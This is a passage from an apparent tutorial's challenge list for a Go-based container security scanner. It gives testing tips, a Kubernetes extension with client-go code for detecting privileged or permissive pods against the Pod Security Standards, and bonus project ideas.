3. Break the code on purpose. Turn a `!=` into a `==`, or delete a line, and run the tests. A change that no test notices shows you where one is missing

**Hints:**
- Coverage tells you which code no test runs. `go test -coverpkg=./internal/... -coverprofile=coverage.out ./...` and `go tool cover -html=coverage.out` show it. It does not tell you whether a test would notice a mistake, which is what step 3 is for
- Remove what a test creates with `t.Cleanup`, not with `defer`. A deferred call does not wait for parallel subtests
- `t.Context()` is already canceled when the cleanup runs. That is why the example uses `context.Background()` there

### Challenge 4.3: Kubernetes Support

**What to build:**
Extend scanner to work with Kubernetes pods, analyzing containers via K8s API instead of Docker API.

**Why it matters:**
Many production deployments use Kubernetes, and the same mistakes exist there: privileged containers, host namespaces, mounted host paths.

**Kubernetes-specific checks:**

1. Pod running as privileged
2. hostNetwork, hostPID, hostIPC enabled
3. Capabilities added beyond defaults
4. securityContext missing or permissive
5. Which of the Pod Security Standards a pod meets

**Where to start:**
Create `internal/k8s/` package with Kubernetes client wrapper.
```go
// internal/k8s/client.go
package k8s

import (
    "context"
    "fmt"

    v1 "k8s.io/api/core/v1"
    metav1 "k8s.io/apimachinery/pkg/apis/meta/v1"
    "k8s.io/client-go/kubernetes"
    "k8s.io/client-go/tools/clientcmd"
)

type Client struct {
    clientset kubernetes.Interface
}

func NewClient(kubeconfig string) (*Client, error) {
    rules := clientcmd.NewDefaultClientConfigLoadingRules()
    rules.ExplicitPath = kubeconfig

    config, err := clientcmd.NewNonInteractiveDeferredLoadingClientConfig(
        rules,
        &clientcmd.ConfigOverrides{},
    ).ClientConfig()
    if err != nil {
        return nil, fmt.Errorf("loading kubeconfig: %w", err)
    }

    clientset, err := kubernetes.NewForConfig(config)
    if err != nil {
        return nil, fmt.Errorf("creating kubernetes client: %w", err)
    }
    return &Client{clientset: clientset}, nil
}

func (c *Client) ListPods(ctx context.Context) ([]v1.Pod, error) {
    pods, err := c.clientset.CoreV1().
        Pods(metav1.NamespaceAll).
        List(ctx, metav1.ListOptions{})
    if err != nil {
        return nil, fmt.Errorf("listing pods: %w", err)
    }
    return pods.Items, nil
}
```

With an empty path, this finds the same configuration as `kubectl`: `$KUBECONFIG`, then `~/.kube/config`, and inside a pod its service account.

**Reading a security context:**

Most fields are pointers, because "not set" is different from "false". And a pod can set defaults for its containers. A check that looks only at the container reports pods that are fine:
```go
// internal/analyzer/kubernetes.go
func isPrivileged(c v1.Container) bool {
    return c.SecurityContext != nil &&
        c.SecurityContext.Privileged != nil &&
        *c.SecurityContext.Privileged
}

func runsAsNonRoot(pod v1.Pod, c v1.Container) bool {
    if c.SecurityContext != nil && c.SecurityContext.RunAsNonRoot != nil {
        return *c.SecurityContext.RunAsNonRoot
    }
    return pod.Spec.SecurityContext != nil &&
        pod.Spec.SecurityContext.RunAsNonRoot != nil &&
        *pod.Spec.SecurityContext.RunAsNonRoot
}
```

**Pod Security Standards:**

Kubernetes defines three levels, and each includes the one before it:

| Level | What a pod has to do for it |
|-------|-----------------------------|
| privileged | Nothing. Every pod meets this level |
| baseline | No privileged containers, no host namespaces, no `hostPath` volumes, no added capabilities outside a short list |
| restricted | Also `runAsNonRoot: true`, `allowPrivilegeEscalation: false`, a seccomp profile of `RuntimeDefault` or `Localhost`, and all capabilities dropped |

The [full list](https://kubernetes.io/docs/concepts/security/pod-security-standards/) is longer. Report the highest level a pod meets and what keeps it from the next one. A pod with `hostNetwork: true` is at the privileged level, because it violates baseline.

**Implementation steps:**

1. Add the k8s.io/client-go dependency and the client wrapper
2. Add a `TargetPod` type and a `kubernetes` target with a `--kubeconfig` flag. Leave the target out of `all`, because most Docker hosts have no cluster
3. Implement the analyzer, with rule IDs such as `K8S-PRIVILEGED`. The CIS Docker Benchmark does not cover pods, so there is no control to attach
4. Reuse `rules.GetCapabilityInfo` and `rules.GetPathInfo` for `capabilities.add` and `hostPath`
5. Determine the Pod Security level

**Hints:**
- `go get k8s.io/client-go` can raise the Go version in `go.mod`. Pick an older release of it if you do not want that
- Look at `initContainers` and `ephemeralContainers` too. A privileged init container is as dangerous as any other
- `k8s.io/client-go/kubernetes/fake` has a client for tests. It implements `kubernetes.Interface`, which is why the wrapper has a field of that type
- Pods of a Deployment are all alike. Report the owner from `OwnerReferences` once, not every replica

**Going deeper:**
- Add NetworkPolicy analysis (check for default deny)
- Check the `pod-security.kubernetes.io/enforce` label of each namespace, which is how a cluster enforces the standards
- Check RBAC permissions (overly permissive service accounts)
- Scan the output of `helm template` before deployment

## Bonus Challenges

### Bonus 1: CVE Scanning Integration

Integrate with Trivy or Grype to add vulnerability scanning.

### Bonus 2: Compliance Report Generator

Map the findings to the requirements of a standard such as PCI DSS, and generate a report for an auditor.

### Bonus 3: Machine Learning Anomaly Detection

Use ML to detect containers behaving abnormally compared to historical patterns.

### Bonus 4: Docker Compose Graph Analyzer

Build dependency graph from compose files, detect circular dependencies and over-permissive network configurations.

### Bonus 5: Browser Extension

Create browser extension that runs docksec when viewing Dockerfiles on GitHub.

## Getting Help

**Stuck on a challenge?**

1. Check the existing code for similar patterns
2. Read Docker SDK documentation: https://pkg.go.dev/github.com/moby/moby/client
3. Review CIS Docker Benchmark: https://www.cisecurity.org/benchmark/docker
4. Look at similar tools: Docker Bench, Trivy, Falco source code

**Found a bug while implementing?**

That's part of the learning process. Debug it:
- Add log statements in analyzer
- Run with --verbose flag
- Use `docker inspect` to verify expected values
- Check Docker daemon logs: `journalctl -u docker`

**Want to contribute your solution?**

Write clean code, add tests, update documentation. These challenges make good portfolio projects.
